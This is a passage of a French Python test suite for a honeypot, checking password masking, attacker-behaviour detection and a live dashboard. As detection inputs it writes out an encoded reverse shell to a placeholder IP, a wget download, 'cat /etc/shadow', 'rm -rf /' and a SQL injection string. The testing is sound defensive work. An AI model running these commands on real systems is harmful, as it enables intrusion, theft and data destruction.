        port = port_libre()
        self._occuper("127.0.0.1", port)
        with Honeypot(ecoutes=[(port, "http")]) as h:
            res = subprocess.run([sys.executable, str(RACINE / "simulateur_attaquant.py"), "--scenario",
                                  "scanner", "--vitesse", "0.2", "--journaux", str(h.dossier)],
                                 capture_output=True, text=True, timeout=90, encoding="utf-8")
            self.assertNotIn("erreur réseau", res.stdout)
            self.assertTrue(h.attendre(lambda: len(h.sessions("http")) >= 10))


# =============================================================================
#  MASQUAGE DES MOTS DE PASSE
# =============================================================================
class TestMasquage(unittest.TestCase):

    def test_masque_partout_par_defaut(self):
        with Honeypot(("telnet",)) as h:
            for _ in range(2):
                c = ClientTCP(h.port("telnet"))
                login_telnet(c, "admin", "Zebra#Unique77")
                c.fermer()
            self.assertTrue(h.attendre(lambda: len(h.sessions("telnet")) == 2 and all(s["fin"] for s in h.sessions("telnet"))))
            rapports = hp.GenerateurRapport(h.dossier).exporter(h.sessions(), "debut", "fin")
            contenus = h.textes_journaux() + "".join(p.read_text("utf-8") for p in rapports)
            self.assertNotIn("Zebra", contenus)
            empreintes = {s["identifiants"][0]["mot_de_passe"] for s in h.sessions("telnet")}
            self.assertEqual(len(empreintes), 1, "même mot de passe → même empreinte")
            self.assertRegex(empreintes.pop(), r"^\*{12} #[0-9a-f]{8}$")

    def test_mot_de_passe_dans_l_url_masque_et_capture(self):
        with Honeypot(("http",)) as h:
            get(h.port("http"), "/login?username=bob&password=UrlSecret99")
            self.assertTrue(h.attendre(lambda: h.sessions("http") and h.sessions("http")[0]["identifiants"]))
            ident = h.sessions("http")[0]["identifiants"][0]
            self.assertEqual(ident["utilisateur"], "bob")
            self.assertRegex(ident["mot_de_passe"], r"^\*{11} #[0-9a-f]{8}$")
            self.assertIn("password=***********+#", h.sessions("http")[0]["commandes"][0]["commande"])
            self.assertNotIn("UrlSecret99", h.textes_journaux())

    def test_noms_de_champs_encodes_et_json(self):
        corps = {
            "user=a&pass%77ord=EncSecret1": "application/x-www-form-urlencoded",
            "user%5Bpassword%5D=EncSecret2&x=1": "application/x-www-form-urlencoded",
            "login=a&pass%2577ord=EncSecret3": "application/x-www-form-urlencoded",
            '{"username": "a", "password": "EncSecret4"}': "application/json",
        }
        with Honeypot(("http",)) as h:
            for donnees, type_contenu in corps.items():
                requete_http(h.port("http"), (f"POST /login HTTP/1.1\r\nHost: x\r\nContent-Type: {type_contenu}"
                                              f"\r\nContent-Length: {len(donnees)}\r\n\r\n{donnees}").encode())
            self.assertTrue(h.attendre(lambda: len(h.sessions("http")) == 4 and all(s["fin"] for s in h.sessions())))
            journaux = h.textes_journaux()
            for n in range(1, 5):
                self.assertNotIn(f"EncSecret{n}", journaux)

    def test_injection_sql_dans_l_url_detectee_malgre_masquage(self):
        with Honeypot(("http",)) as h:
            get(h.port("http"), "/login?user=a&password=%27%20OR%20%271%27%3D%271", ip_source="127.0.0.42")
            self.assertTrue(h.attendre(lambda: "injection_sql" in h.alertes("127.0.0.42")))
            self.assertNotIn("OR '1'='1", h.textes_journaux())
            self.assertNotIn("%27%20OR", h.textes_journaux())

    def test_simple_recherche_n_est_pas_un_login(self):
        with Honeypot(("http",)) as h:
            get(h.port("http"), "/search?user=bob&q=test")
            self.assertTrue(h.attendre(lambda: h.sessions("http") and h.sessions("http")[0]["fin"]))
            self.assertEqual(h.sessions("http")[0]["identifiants"], [])
            self.assertIn("/search?user=bob&q=test", h.textes_journaux())

    def test_option_mots_de_passe_en_clair(self):
        with Honeypot(("telnet",), masquer=False) as h:
            c = ClientTCP(h.port("telnet"))
            login_telnet(c, "admin", "Zebra#Unique77")
            c.fermer()
            self.assertTrue(h.attendre(lambda: "Zebra#Unique77" in h.textes_journaux()))


# =============================================================================
#  DÉTECTION COMPORTEMENTALE
# =============================================================================
class TestComportement(unittest.TestCase):

    def _session_telnet(self, h, ip, mot_de_passe="toor"):
        c = ClientTCP(h.port("telnet"), ip)
        login_telnet(c, "root", mot_de_passe)
        return c

    def test_saisie_automatisee(self):
        with Honeypot(("telnet",)) as h:
            c = self._session_telnet(h, "127.0.0.71")
            c.sock.sendall(b"id\r\npwd\r\nhostname\r\nw\r\nuptime\r\ndate\r\n")  # 6 commandes d'un coup
            c.lire(None, delai=3)
            c.fermer()
            self.assertTrue(h.attendre(lambda: "saisie_automatisee" in h.alertes("127.0.0.71")))

    def test_rythme_mecanique(self):
        with Honeypot(("telnet",)) as h:
            c = self._session_telnet(h, "127.0.0.72")
            for n in range(8):
                c.envoyer(f"echo {n}")
                time.sleep(0.6)
            c.fermer()
            alertes = h.alertes("127.0.0.72")
            self.assertIn("rythme_mecanique", alertes)
            self.assertNotIn("saisie_automatisee", alertes)

    def test_obfuscation_detectee_la_ou_les_regex_echouent(self):
        with Honeypot(("telnet",)) as h:
            c = self._session_telnet(h, "127.0.0.73")
            c.commande("echo YmFzaCAtaSA+JiAvZGV2L3RjcC8yMDMuMC4xMTMuNjYvNDQ0NCAwPiYx | base64 -d | bash")
            c.fermer()
            self.assertTrue(h.attendre(lambda: "obfuscation" in h.alertes("127.0.0.73")))
            self.assertNotIn("reverse_shell", h.alertes("127.0.0.73"))

    def test_cle_ssh_non_signalee_comme_obfuscation(self):
        with Honeypot(("telnet",)) as h:
            c = self._session_telnet(h, "127.0.0.74")
            c.commande("echo 'ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQC7vbqajDhA0x4zP9 a@b' >> ~/.ssh/authorized_keys")
            c.fermer()
            time.sleep(0.5)
            self.assertNotIn("obfuscation", h.alertes("127.0.0.74"))

    def test_balayage_multi_services(self):
        with Honeypot(("telnet", "http")) as h:
            get(h.port("http"), "/", ip_source="127.0.0.75")
            c = ClientTCP(h.port("telnet"), "127.0.0.75")
            c.lire("login: ")
            c.fermer()
            self.assertTrue(h.attendre(lambda: "balayage_services" in h.alertes("127.0.0.75")))

    def test_rafale_de_connexions(self):
        with Honeypot(("http",)) as h:
            for _ in range(10):
                get(h.port("http"), "/", ip_source="127.0.0.76")
            self.assertTrue(h.attendre(lambda: "rafale_connexions" in h.alertes("127.0.0.76")))
            nb = sum(1 for s in h.sessions() for a in s["alertes"] if a["regle"] == "rafale_connexions")
            self.assertEqual(nb, 1, "alerte par IP non répétée à chaque connexion")

    def test_pulverisation_identifiants(self):
        with Honeypot(("http",)) as h:
            for nom in ("alice", "bob", "carol", "dave", "eve"):
                post(h.port("http"), "/login", f"username={nom}&password=x", "127.0.0.77")
            self.assertTrue(h.attendre(lambda: "pulverisation" in h.alertes("127.0.0.77")))

    def test_chaine_d_attaque(self):
        with Honeypot(("telnet",)) as h:
            c = self._session_telnet(h, "127.0.0.78")
            for ligne in ("whoami", "cat /etc/shadow", "wget http://198.51.100.9/x.sh"):
                c.commande(ligne)
                time.sleep(1.0)
            c.fermer()
            self.assertTrue(h.attendre(lambda: "chaine_attaque" in h.alertes("127.0.0.78")))

    def test_session_statistiquement_atypique(self):
        analyseur = hp.AnalyseurComportemental()
        for n in range(6):
            s = hp.Session(f"10.0.0.{n}", 1000, 22, "ssh")
            s.commandes = [{"commande": "ls"}] * (2 + n % 2)
            self.assertEqual(analyseur.apres_session(s), [])
        anormale = hp.Session("10.0.0.99", 1000, 22, "ssh")
        anormale.commandes = [{"commande": "ls"}] * 40
        self.assertEqual([r.nom for r, _ in analyseur.apres_session(anormale)], ["session_atypique"])

    def test_pas_de_faux_positif_sur_un_humain(self):
        with Honeypot(("telnet",)) as h:
            c = self._session_telnet(h, "127.0.0.79")
            for ligne, pause in (("ls", 1.3), ("pwd", 2.1), ("cd /var/www", 0.9), ("ls -la", 1.8), ("date", 1.1),
                                 ("uptime", 2.4), ("df -h", 1.0)):
                c.commande(ligne)
                time.sleep(pause)
            c.fermer()
            time.sleep(0.5)
            self.assertFalse({"saisie_automatisee", "rythme_mecanique", "obfuscation"} & h.alertes("127.0.0.79"))


# =============================================================================
#  TABLEAU DE BORD (rafraîchissement temps réel)
# =============================================================================
class TableauCompteur(hp.TableauDeBord):
    """TableauDeBord instrumenté : compte les rafraîchissements demandés par rich.Live."""
    appels = 0

    def __rich__(self):
        TableauCompteur.appels += 1
        return super().__rich__()


class TestTableauDeBord(unittest.TestCase):

    def _ajouter_intrusion(self, moniteur, ip, commande):
        s = hp.Session(ip, 40000, 2222, "ssh")
        moniteur.connexion(s)
        moniteur.commande(s, commande)
        return s

    def test_rendu_suit_les_donnees(self):
        with Honeypot(("http",)) as h:
            console = Console(record=True, width=150, height=44, force_terminal=True, file=io.StringIO())
            tableau = hp.TableauDeBord(h.moniteur, h.serveur, h.config, console)
            console.print(tableau.rendre())
            avant = console.export_text()
            self.assertNotIn("10.9.8.7", avant)
            self._ajouter_intrusion(h.moniteur, "10.9.8.7", "cat /etc/shadow")
            console.print(tableau.rendre())
            apres = console.export_text()
            self.assertIn("10.9.8.7", apres)
            self.assertIn("ALERTE", apres)

    def test_rafraichissement_live_quatre_fois_par_seconde(self):
        with Honeypot(("http",)) as h:
            sortie = io.StringIO()
            console = Console(file=sortie, width=150, height=44, force_terminal=True, color_system=None)
            TableauCompteur.appels = 0
            tableau = TableauCompteur(h.moniteur, h.serveur, h.config, console)
            with Live(tableau, console=console, refresh_per_second=4, screen=False):
                time.sleep(1.5)
                appels_avant = TableauCompteur.appels
                self._ajouter_intrusion(h.moniteur, "10.1.2.3", "uname -a")
                time.sleep(1.5)
            total = TableauCompteur.appels
            self.assertGreaterEqual(appels_avant, 4)
            self.assertGreaterEqual(total, 10)
            self.assertIn("10.1.2.3", sortie.getvalue(), "la nouvelle IP doit apparaître sans relancer")

    def test_rendu_toutes_tailles_de_terminal(self):
        with Honeypot(("http",)) as h:
            self._ajouter_intrusion(h.moniteur, "10.5.5.5", "wget http://198.51.100.1/a")
            for largeur, hauteur in ((80, 24), (120, 30), (150, 44), (220, 60)):
                console = Console(record=True, width=largeur, height=hauteur, force_terminal=True, file=io.StringIO())
                console.print(hp.TableauDeBord(h.moniteur, h.serveur, h.config, console).rendre())
                lignes = console.export_text().splitlines()
                self.assertEqual(len(lignes), hauteur, f"{largeur}x{hauteur}")
                self.assertTrue(all(len(l) <= largeur for l in lignes))

    def test_bandeau_alerte_puis_retour_au_calme(self):
        with Honeypot(("http",)) as h:
            self._ajouter_intrusion(h.moniteur, "10.6.6.6", "rm -rf /")
            console = Console(record=True, width=150, height=44, force_terminal=True, file=io.StringIO())
            tableau = hp.TableauDeBord(h.moniteur, h.serveur, h.config, console)
            console.print(tableau.rendre())
            self.assertIn("ALERTE CRITIQUE", console.export_text())
            h.moniteur.derniere_alerte["instant"] -= 11  # l'alerte date de plus de 10 s
            console.print(tableau.rendre())
            self.assertIn("Surveillance active", console.export_text())


# =============================================================================
#  NON-RÉGRESSION DE BOUT EN BOUT
# =============================================================================
class TestBoutEnBout(unittest.TestCase):

    def test_simulateur_cinq_attaquants(self):
        with Honeypot(("ssh", "telnet", "http")) as h:
            res = subprocess.run([sys.executable, str(RACINE / "simulateur_attaquant.py"), "--vitesse", "0.3",
                                  "--journaux", str(h.dossier)],
                                 capture_output=True, text=True, timeout=180, encoding="utf-8")
            self.assertEqual(res.returncode, 0, res.stderr[-500:])
            self.assertEqual(res.stdout.count("accès obtenu au shell"), 4)
            self.assertNotIn("erreur réseau", res.stdout)
            self.assertTrue(h.attendre(lambda: all(s["fin"] for s in h.sessions()), 10))
            self.assertGreaterEqual(len(h.sessions()), 15)
            self.assertEqual({s["ip_source"] for s in h.sessions()},
                             {"127.0.0.2", "127.0.0.3", "127.0.0.4", "127.0.0.5", "127.0.0.6"})
            for regle in ("reverse_shell", "botnet", "cryptominage", "brute_force", "injection_sql", "log4shell"):
                self.assertIn(regle, h.alertes())

    def test_ligne_de_commande_complete(self):
        dossier = Path(tempfile.mkdtemp(prefix="honeytrap_cli_"))
        self.addCleanup(shutil.rmtree, dossier, True)
        ports = [port_libre() for _ in range(3)]
        proc = subprocess.Popen([sys.executable, str(RACINE / "honeypot.py"), "-p", *map(str, ports),
                                 "-s", "ssh", "telnet", "http", "--no-live", "--duration", "10",
                                 "-o", str(dossier)], stdout=subprocess.PIPE, stderr=subprocess.STDOUT,
                                text=True, encoding="utf-8")
        self.assertTrue(Honeypot.attendre(lambda: (dossier / "ports_actifs.json").exists(), 15))
        time.sleep(1)
        post(ports[2], "/login", "username=cli&password=SecretCli42")
        sortie, _ = proc.communicate(timeout=60)
        self.assertEqual(proc.returncode, 0, sortie[-800:])
        self.assertIn("Bilan de la surveillance", sortie)
        self.assertIn("Imen Alouani", sortie)
        fichiers = {p.name for p in dossier.iterdir()}
        for attendu in ("honeypot.log", "honeypot_events.jsonl", "ports_actifs.json"):
            self.assertIn(attendu, fichiers)
        # La clé d'hôte n'existe que si le SSH chiffré est disponible (paramiko installé).
        if paramiko is not None:
            self.assertIn("ssh_host_rsa_key", fichiers)
        else:
            self.assertNotIn("ssh_host_rsa_key", fichiers)
        self.assertTrue(any(n.endswith(".html") for n in fichiers))
        self.assertNotIn("SecretCli42", (dossier / "honeypot_events.jsonl").read_text("utf-8"))
        res = subprocess.run([sys.executable, str(RACINE / "honeypot.py"), "--report-from",
                              str(dossier / "honeypot_events.jsonl"), "-o", str(dossier / "rapport")],
                             capture_output=True, text=True, timeout=60, encoding="utf-8")
        self.assertEqual(res.returncode, 0)
        self.assertIn("Rapport généré à partir de 1 session", res.stdout)


if __name__ == "__main__":
    unittest.main(verbosity=2)
